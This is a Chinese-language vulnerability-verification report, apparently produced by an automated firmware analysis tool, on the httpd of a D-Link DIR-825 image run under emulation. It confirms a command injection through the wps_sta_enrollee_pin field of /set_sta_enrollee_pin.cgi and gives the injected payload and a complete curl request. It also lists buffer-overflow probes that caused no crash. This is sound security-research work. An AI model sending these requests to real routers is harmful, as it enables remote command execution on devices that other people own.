# 动态验证（待人工复核）

- 目标：`/home/vboxuser/dir825-rootfs-clean-20261228e/sbin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 3 · `sub_413C60` → system[cmdi]

- 结论：**动态确认（命令执行）**
- 源：get_cgi(wps_sta_enrollee_pin) · via `v11` · 端点 `/set_sta_enrollee_pin.cgi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `wps_sta_enrollee_pin` = `x'$(echo x>m13628fc6a9)'` | 命令已执行 |  |

```
curl -sS -X POST "http://192.168.0.1:80/set_sta_enrollee_pin.cgi" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "wps_sta_enrollee_pin=x%27%24%28echo%20x%3Em13628fc6a9%29%27"
```

## 链 0 · `sub_413C60` → sprintf[bof]

- 结论：**未打出崩溃**
- 源：get_cgi(html_response_page) · via `a1` · 端点 `/set_sta_enrollee_pin.cgi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `html_response_page` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `html_response_page` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `html_response_page` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `html_response_page` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `html_response_page` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/set_sta_enrollee_pin.cgi" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "html_response_page=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

